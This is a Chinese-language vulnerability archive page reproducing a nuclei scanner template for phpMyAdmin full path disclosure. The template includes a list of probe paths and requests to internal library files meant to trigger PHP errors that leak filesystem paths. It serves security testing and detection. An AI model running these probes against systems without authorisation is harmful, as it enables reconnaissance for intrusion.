---
title: 'phpmyadmin-fpd: phpMyAdmin - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: phpmyadmin
product: phpMyAdmin
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/phpmyadmin/phpmyadmin-fpd.yaml
biupoc_url: https://poc.biu.life/ti/NMDGa8N7OCw6W3YptYNKFZZPOUeFXQ1q_EN_PuGYPXLtcsB3ZkCEiWYXkoZQNHVJkuEdaDTJiE43rpkRSZywO7NiIpS5AA
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/misconfiguration/phpmyadmin/phpmyadmin-fpd.yaml
- https://www.phpmyadmin.net/security/PMASA-2015-6/
- https://github.com/advisories/GHSA-rmmf-5xhh-gg27
- https://github.com/advisories/GHSA-wm9c-vcv2-vpqc
- https://www.tenable.com/plugins/nessus/90428
- https://nvd.nist.gov/vuln/detail/CVE-2016-6610
- https://seclists.org/fulldisclosure/2011/Oct/690
- https://pentest-tools.com/vulnerabilities-exploits/phpmyadmin-show-config-errorsphp-full-path-information-disclosure-vulnerability_8374
- https://s4e.io/tools/phpmyadmin-full-path-disclosure-scanner
---

# phpmyadmin-fpd: phpMyAdmin - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/NMDGa8N7OCw6W3YptYNKFZZPOUeFXQ1q_EN_PuGYPXLtcsB3ZkCEiWYXkoZQNHVJkuEdaDTJiE43rpkRSZywO7NiIpS5AA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：phpMyAdmin
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

Detected potential Full Path Disclosure (FPD) via directly accessible phpMyAdmin files that may throw PHP errors revealing filesystem paths when error display is enabled.

## PoC

```yaml
id: phpmyadmin-fpd

info:
  name: phpMyAdmin - Full Path Disclosure
  author: DhiyaneshDk
  severity: low
  description: |
    Detected potential Full Path Disclosure (FPD) via directly accessible phpMyAdmin files that may throw PHP errors revealing filesystem paths when error display is enabled.
  metadata:
    verified: true
    max-request: 1
    shodan-query: html:"phpmyadmin"
  tags: exposure,fpd,phpmyadmin,php,vuln

flow: http(1) && http(2)

http:
  - method: GET
    path:
      - "{{BaseURL}}{{paths}}"

    payloads:
      paths:
        - ""
        - "/phpmyadmin/"
        - "/admin/phpmyadmin/"
        - "/_phpmyadmin/"
        - "/administrator/components/com_joommyadmin/phpmyadmin/"
        - "/apache-default/phpmyadmin/"
        - "/blog/phpmyadmin/"
        - "/forum/phpmyadmin/"
        - "/php/phpmyadmin/"
        - "/typo3/phpmyadmin/"
        - "/web/phpmyadmin/"
        - "/xampp/phpmyadmin/"
        - "/phpMyAdmin/"
        - "/phpma/"
        - "/phpMyAdmin/index.php"

    stop-at-first-match: true
    matchers:
      - type: dsl
        dsl:
          - 'contains_any(tolower(body), "alt=\"phpMyAdmin", "name=\"pma_username", "/pmahomme/")'
        internal: true

  - method: GET
    path:
      - "{{BaseURL}}/phpmyadmin/libraries/advisory_rules_generic.php"
      - "{{BaseURL}}/phpmyadmin/libraries/phpseclib/Crypt/AES.php"
      - "{{BaseURL}}/phpmyadmin/libraries/phpseclib/Crypt/Rijndael.php"

    stop-at-first-match: true

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200 || status_code == 500'
          - 'contains(body, "phpmyadmin")'
          - 'contains_any(body, "Fatal error", "require_once", "Error")'
        condition: and
# digest: 490a00463044021f7546920c5d33ff859eb23cc1f0ac51056f316c959edd72fcd839540edd825a0221009a25cf7d39e8c67da61a746cecf8bae3db1fba4917473def538aea3143450f31:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_phpmyadmin-fpd-phpmyadmin-full-path-disclosure.yaml`](../../pocs/2026/2026_phpmyadmin-fpd-phpmyadmin-full-path-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/phpmyadmin/phpmyadmin-fpd.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/misconfiguration/phpmyadmin/phpmyadmin-fpd.yaml
- https://www.phpmyadmin.net/security/PMASA-2015-6/
- https://github.com/advisories/GHSA-rmmf-5xhh-gg27
- https://github.com/advisories/GHSA-wm9c-vcv2-vpqc
- https://www.tenable.com/plugins/nessus/90428
- https://nvd.nist.gov/vuln/detail/CVE-2016-6610
- https://seclists.org/fulldisclosure/2011/Oct/690
- https://pentest-tools.com/vulnerabilities-exploits/phpmyadmin-show-config-errorsphp-full-path-information-disclosure-vulnerability_8374
- https://s4e.io/tools/phpmyadmin-full-path-disclosure-scanner
